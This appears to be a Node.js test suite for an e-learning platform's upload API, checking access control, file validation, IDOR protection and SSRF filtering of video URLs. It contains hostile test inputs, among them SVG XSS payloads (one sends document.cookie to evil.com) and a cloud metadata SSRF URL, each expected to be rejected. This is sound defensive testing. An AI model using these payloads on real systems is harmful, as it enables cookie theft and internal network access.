const { describe, it, before, after } = require("node:test");
const assert = require("node:assert/strict");
const request = require("supertest");
const app = require("../src/app");
const { connectDatabase, disconnectDatabase } = require("../src/database/database");
const User = require("../src/models/User.model");
const Upload = require("../src/models/Upload.model");
const cloudinaryService = require("../src/services/cloudinary.service");
const env = require("../src/config/env.config");
const { hashPassword } = require("../src/utils/password");
const { USER_ROLES, ACCOUNT_STATUS } = require("../src/config/constants.config");

describe("Phase 7 - Media Uploads & Security Suite", () => {
  let adminCookie = "";
  let instructorACookie = "";
  let instructorBCookie = "";
  let studentCookie = "";

  const adminEmail = "phase7.upload.admin@example.com";
  const instructorAEmail = "phase7.upload.instructorA@example.com";
  const instructorBEmail = "phase7.upload.instructorB@example.com";
  const studentEmail = "phase7.upload.student@example.com";
  const defaultPassword = "Password123!";

  let uploadedAssetPublicId = "";

  before(async () => {
    await connectDatabase();

    // Clean up test users and uploads
    await User.deleteMany({
      email: { $in: [adminEmail, instructorAEmail, instructorBEmail, studentEmail] },
    });
    await Upload.deleteMany({ publicId: { $regex: /phase7/ } });

    const hashedPassword = await hashPassword(defaultPassword);

    await User.create({
      name: "Upload Admin",
      email: adminEmail,
      password: hashedPassword,
      role: USER_ROLES.ADMIN,
      status: ACCOUNT_STATUS.ACTIVE,
    });

    await User.create({
      name: "Upload Instructor A",
      email: instructorAEmail,
      password: hashedPassword,
      role: USER_ROLES.INSTRUCTOR,
      status: ACCOUNT_STATUS.ACTIVE,
    });

    await User.create({
      name: "Upload Instructor B",
      email: instructorBEmail,
      password: hashedPassword,
      role: USER_ROLES.INSTRUCTOR,
      status: ACCOUNT_STATUS.ACTIVE,
    });

    await User.create({
      name: "Upload Student",
      email: studentEmail,
      password: hashedPassword,
      role: USER_ROLES.STUDENT,
      status: ACCOUNT_STATUS.ACTIVE,
    });

    // Login each to capture cookies
    const adminRes = await request(app)
      .post("/api/v1/auth/login")
      .send({ email: adminEmail, password: defaultPassword });
    adminCookie = adminRes.headers["set-cookie"]?.[0] || "";

    const instARes = await request(app)
      .post("/api/v1/auth/login")
      .send({ email: instructorAEmail, password: defaultPassword });
    instructorACookie = instARes.headers["set-cookie"]?.[0] || "";

    const instBRes = await request(app)
      .post("/api/v1/auth/login")
      .send({ email: instructorBEmail, password: defaultPassword });
    instructorBCookie = instBRes.headers["set-cookie"]?.[0] || "";

    const stuRes = await request(app)
      .post("/api/v1/auth/login")
      .send({ email: studentEmail, password: defaultPassword });
    studentCookie = stuRes.headers["set-cookie"]?.[0] || "";
  });

  after(async () => {
    await Upload.deleteMany({ publicId: { $regex: /phase7/ } });
    await User.deleteMany({
      email: { $in: [adminEmail, instructorAEmail, instructorBEmail, studentEmail] },
    });
    await disconnectDatabase();
  });

  it("1. Unauthenticated request to upload endpoints is rejected with HTTP 404", async () => {
    const res = await request(app).post("/api/v1/uploads/image");
    assert.equal(res.status, 404);
    assert.equal(res.body.success, false);
  });

  it("2. Student role attempting to upload is rejected with HTTP 404", async () => {
    const res = await request(app)
      .post("/api/v1/uploads/image")
      .set("Cookie", studentCookie);
    assert.equal(res.status, 404);
    assert.equal(res.body.success, false);
  });

  it("3. Upload image without file returns HTTP 400 Bad Request", async () => {
    const res = await request(app)
      .post("/api/v1/uploads/image")
      .set("Cookie", instructorACookie);
    assert.equal(res.status, 400);
    assert.equal(res.body.success, false);
  });

  it("4. Uploading invalid file extension (e.g. .exe) is rejected with HTTP 400", async () => {
    const badBuffer = Buffer.from("MZ malicious executable code");
    const res = await request(app)
      .post("/api/v1/uploads/image")
      .set("Cookie", instructorACookie)
      .attach("file", badBuffer, "payload.exe");

    assert.equal(res.status, 400);
    assert.equal(res.body.success, false);
    assert.match(res.body.message, /invalid file extension/i);
  });

  it("5. Uploading SVG file directly (.svg) is completely rejected with HTTP 400", async () => {
    const svgBuffer = Buffer.from(
      `<svg xmlns="http://www.w3.org/2000/svg"><circle cx="10" cy="10" r="10"/></svg>`
    );
    const res = await request(app)
      .post("/api/v1/uploads/image")
      .set("Cookie", instructorACookie)
      .attach("file", svgBuffer, "vector.svg");

    assert.equal(res.status, 400);
    assert.equal(res.body.success, false);
    assert.match(res.body.message, /invalid file extension/i);
  });

  it("6. Uploading SVG with malicious <script> disguised as .png is rejected with HTTP 400", async () => {
    const xssSvg = Buffer.from(
      `<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.cookie)</script></svg>`
    );
    const res = await request(app)
      .post("/api/v1/uploads/image")
      .set("Cookie", instructorACookie)
      .attach("file", xssSvg, "disguised_xss.png");

    assert.equal(res.status, 400);
    assert.equal(res.body.success, false);
    assert.match(res.body.message, /magic byte check failed/i);
  });

  it("7. Uploading SVG with event handlers (onload) disguised as .pdf resource is rejected with HTTP 400", async () => {
    const onloadSvg = Buffer.from(
      `<?xml version="1.0"?><svg onload="fetch('https://evil.com/'+document.cookie)"></svg>`
    );
    const res = await request(app)
      .post("/api/v1/uploads/resource")
      .set("Cookie", instructorACookie)
      .attach("file", onloadSvg, "document.pdf");

    assert.equal(res.status, 400);
    assert.equal(res.body.success, false);
    assert.match(res.body.message, /verification failed/i);
  });

  it("8. Uploading SVG with <foreignObject> disguised as .webp is rejected with HTTP 400", async () => {
    const foreignObjSvg = Buffer.from(
      `<svg><foreignObject width="100" height="100"><body xmlns="http://www.w3.org/1999/xhtml"><script>alert(1)</script></body></foreignObject></svg>`
    );
    const res = await request(app)
      .post("/api/v1/uploads/image")
      .set("Cookie", instructorACookie)
      .attach("file", foreignObjSvg, "graphic.webp");

    assert.equal(res.status, 400);
    assert.equal(res.body.success, false);
  });

  it("9. Uploading file exceeding size limit (> 5MB) is rejected with HTTP 400", async () => {
    const oversizedBuffer = Buffer.alloc(5 * 1024 * 1024 + 10240);
    // Write PNG header
    oversizedBuffer[0] = 0x89;
    oversizedBuffer[1] = 0x50;
    oversizedBuffer[2] = 0x4e;
    oversizedBuffer[3] = 0x47;
    oversizedBuffer[4] = 0x0d;
    oversizedBuffer[5] = 0x0a;
    oversizedBuffer[6] = 0x1a;
    oversizedBuffer[7] = 0x0a;

    const res = await request(app)
      .post("/api/v1/uploads/image")
      .set("Cookie", instructorACookie)
      .attach("file", oversizedBuffer, "huge_photo.png");

    assert.equal(res.status, 400);
    assert.equal(res.body.success, false);
    assert.match(res.body.message, /exceeds size limit/i);
  });

  it("10. Instructor A uploading a valid PNG image succeeds with HTTP 201, records ownership", async (t) => {
    t.mock.method(cloudinaryService, "uploadImage", async (buffer, options = {}) => {
      const folder = options.folder || "phase7_uploads";
      const publicId = `${folder}/phase7_mock_${Date.now()}`;
      const secureUrl = `https://res.cloudinary.com/verdant-demo/image/upload/v1/${publicId}.png`;
      return {
        url: secureUrl,
        secureUrl,
        publicId,
        format: "png",
        width: 1,
        height: 1,
        bytes: buffer.length,
        resourceType: "image",
      };
    });

    const validPng = Buffer.from([
      0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a,
      0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52,
      0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x01,
      0x08, 0x06, 0x00, 0x00, 0x00, 0x1f, 0x15, 0xc4,
      0x89
    ]);

    const res = await request(app)
      .post("/api/v1/uploads/image")
      .set("Cookie", instructorACookie)
      .field("folder", "phase7_uploads")
      .attach("file", validPng, "sample_thumbnail.png");

    assert.equal(res.status, 201);
    assert.equal(res.body.success, true);
    assert.ok(res.body.data.url);
    assert.ok(res.body.data.publicId);

    uploadedAssetPublicId = res.body.data.publicId;

    // Verify ownership was recorded in Upload model
    const record = await Upload.findOne({ publicId: uploadedAssetPublicId });
    assert.ok(record, "Upload record must exist in MongoDB");
    assert.equal(record.resourceType, "image");
  });

  it("11. Instructor B attempting to delete Instructor A's asset is rejected with HTTP 403 Forbidden (IDOR protection)", async () => {
    const res = await request(app)
      .delete("/api/v1/uploads")
      .set("Cookie", instructorBCookie)
      .send({ publicId: uploadedAssetPublicId });

    assert.equal(res.status, 403);
    assert.equal(res.body.success, false);
    assert.match(res.body.message, /permission/i);

    // Verify asset record still exists
    const record = await Upload.findOne({ publicId: uploadedAssetPublicId });
    assert.ok(record, "Asset must not be deleted by unauthorized user");
  });

  it("12. Instructor A (asset owner) can successfully delete their own asset (HTTP 200)", async (t) => {
    t.mock.method(cloudinaryService, "deleteAsset", async () => true);

    const res = await request(app)
      .delete("/api/v1/uploads")
      .set("Cookie", instructorACookie)
      .send({ publicId: uploadedAssetPublicId });

    assert.equal(res.status, 200);
    assert.equal(res.body.success, true);

    const record = await Upload.findOne({ publicId: uploadedAssetPublicId });
    assert.equal(record, null, "Asset record should be deleted");
  });

  it("13. Admin has permission to delete any asset or orphan asset (HTTP 200)", async (t) => {
    t.mock.method(cloudinaryService, "deleteAsset", async () => true);

    // Admin deleting arbitrary/orphan publicId
    const res = await request(app)
      .delete("/api/v1/uploads")
      .set("Cookie", adminCookie)
      .send({ publicId: "phase7_orphan_asset" });

    assert.equal(res.status, 200);
    assert.equal(res.body.success, true);
  });

  it("14. Production Cloudinary check: missing credentials in production environment throws operational error", async () => {
    const envConfigPath = require.resolve("../src/config/env.config");
    const cloudinaryConfigPath = require.resolve("../src/config/cloudinary.config");
    const cloudinaryServicePath = require.resolve("../src/services/cloudinary.service");
    const origNodeEnv = process.env.NODE_ENV;
    const origCloud = process.env.CLOUDINARY_CLOUD_NAME;
    const origKey = process.env.CLOUDINARY_API_KEY;
    const origSecret = process.env.CLOUDINARY_API_SECRET;

    process.env.NODE_ENV = "production";
    process.env.CLOUDINARY_CLOUD_NAME = "";
    process.env.CLOUDINARY_API_KEY = "";
    process.env.CLOUDINARY_API_SECRET = "";
    delete require.cache[envConfigPath];
    delete require.cache[cloudinaryConfigPath];
    delete require.cache[cloudinaryServicePath];

    try {
      const isolatedService = require("../src/services/cloudinary.service");
      const validBuffer = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
      await assert.rejects(
        async () => {
          await isolatedService.uploadImage(validBuffer);
        },
        (err) => {
          assert.match(err.message, /not configured in production/i);
          return true;
        }
      );
    } finally {
      if (origNodeEnv === undefined) delete process.env.NODE_ENV;
      else process.env.NODE_ENV = origNodeEnv;
      if (origCloud === undefined) delete process.env.CLOUDINARY_CLOUD_NAME;
      else process.env.CLOUDINARY_CLOUD_NAME = origCloud;
      if (origKey === undefined) delete process.env.CLOUDINARY_API_KEY;
      else process.env.CLOUDINARY_API_KEY = origKey;
      if (origSecret === undefined) delete process.env.CLOUDINARY_API_SECRET;
      else process.env.CLOUDINARY_API_SECRET = origSecret;
      delete require.cache[envConfigPath];
      delete require.cache[cloudinaryConfigPath];
      delete require.cache[cloudinaryServicePath];
    }
  });

  it("15. Development fallback check: in dev/test without credentials, returns simulated CDN URL", async () => {
    const envConfigPath = require.resolve("../src/config/env.config");
    const cloudinaryConfigPath = require.resolve("../src/config/cloudinary.config");
    const cloudinaryServicePath = require.resolve("../src/services/cloudinary.service");
    const origCloud = process.env.CLOUDINARY_CLOUD_NAME;
    const origKey = process.env.CLOUDINARY_API_KEY;
    const origSecret = process.env.CLOUDINARY_API_SECRET;

    process.env.CLOUDINARY_CLOUD_NAME = "";
    process.env.CLOUDINARY_API_KEY = "";
    process.env.CLOUDINARY_API_SECRET = "";
    delete require.cache[envConfigPath];
    delete require.cache[cloudinaryConfigPath];
    delete require.cache[cloudinaryServicePath];

    try {
      const isolatedService = require("../src/services/cloudinary.service");
      const validPng = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
      const res = await isolatedService.uploadImage(validPng, { folder: "test_dev" });
      assert.ok(res.secureUrl);
      assert.match(res.secureUrl, /res\.cloudinary\.com\/verdant-demo/);
    } finally {
      if (origCloud === undefined) delete process.env.CLOUDINARY_CLOUD_NAME;
      else process.env.CLOUDINARY_CLOUD_NAME = origCloud;
      if (origKey === undefined) delete process.env.CLOUDINARY_API_KEY;
      else process.env.CLOUDINARY_API_KEY = origKey;
      if (origSecret === undefined) delete process.env.CLOUDINARY_API_SECRET;
      else process.env.CLOUDINARY_API_SECRET = origSecret;
      delete require.cache[envConfigPath];
      delete require.cache[cloudinaryConfigPath];
      delete require.cache[cloudinaryServicePath];
    }
  });

  it("16. Video validation rejects YouTube provider with mismatched hostname (HTTP 400)", async () => {
    const res = await request(app)
      .post("/api/v1/uploads/video-ref")
      .set("Cookie", instructorACookie)
      .send({
        videoUrl: "https://attacker.com/watch?v=12345",
        provider: "youtube",
      });

    assert.equal(res.status, 400);
    assert.match(res.body.message, /does not match YouTube provider/i);
  });

  it("17. Video validation rejects Vimeo provider with mismatched hostname (HTTP 400)", async () => {
    const res = await request(app)
      .post("/api/v1/uploads/video-ref")
      .set("Cookie", instructorACookie)
      .send({
        videoUrl: "https://evil-site.com/video/98765",
        provider: "vimeo",
      });

    assert.equal(res.status, 400);
    assert.match(res.body.message, /does not match Vimeo provider/i);
  });

  it("18. Video validation rejects localhost, loopback, and private IP addresses (HTTP 400)", async () => {
    const loopbackRes = await request(app)
      .post("/api/v1/uploads/video-ref")
      .set("Cookie", instructorACookie)
      .send({ videoUrl: "http://127.0.0.1:5000/media.mp4" });
    assert.equal(loopbackRes.status, 400);
    assert.match(loopbackRes.body.message, /internal, loopback, and private/i);

    const localhostRes = await request(app)
      .post("/api/v1/uploads/video-ref")
      .set("Cookie", instructorACookie)
      .send({ videoUrl: "http://localhost:3000/stream.m3u8" });
    assert.equal(localhostRes.status, 400);

    const linkLocalRes = await request(app)
      .post("/api/v1/uploads/video-ref")
      .set("Cookie", instructorACookie)
      .send({ videoUrl: "http://169.254.169.254/latest/meta-data/" });
    assert.equal(linkLocalRes.status, 400);

    const privateRes = await request(app)
      .post("/api/v1/uploads/video-ref")
      .set("Cookie", instructorACookie)
      .send({ videoUrl: "http://192.168.1.50/video.mp4" });
    assert.equal(privateRes.status, 400);
  });

  it("19. Video validation correctly accepts valid YouTube and Vimeo URLs with auto-detection", async () => {
    const ytRes = await request(app)
      .post("/api/v1/uploads/video-ref")
      .set("Cookie", instructorACookie)
      .send({
        videoUrl: "https://www.youtube.com/watch?v=dQw4w9WgXcQ",
        duration: 212,
      });

    assert.equal(ytRes.status, 200);
    assert.equal(ytRes.body.data.provider, "youtube");

    const vimeoRes = await request(app)
      .post("/api/v1/uploads/video-ref")
      .set("Cookie", instructorACookie)
      .send({
        videoUrl: "https://player.vimeo.com/video/76979871",
        duration: 180,
      });

    assert.equal(vimeoRes.status, 200);
    assert.equal(vimeoRes.body.data.provider, "vimeo");
  });
});
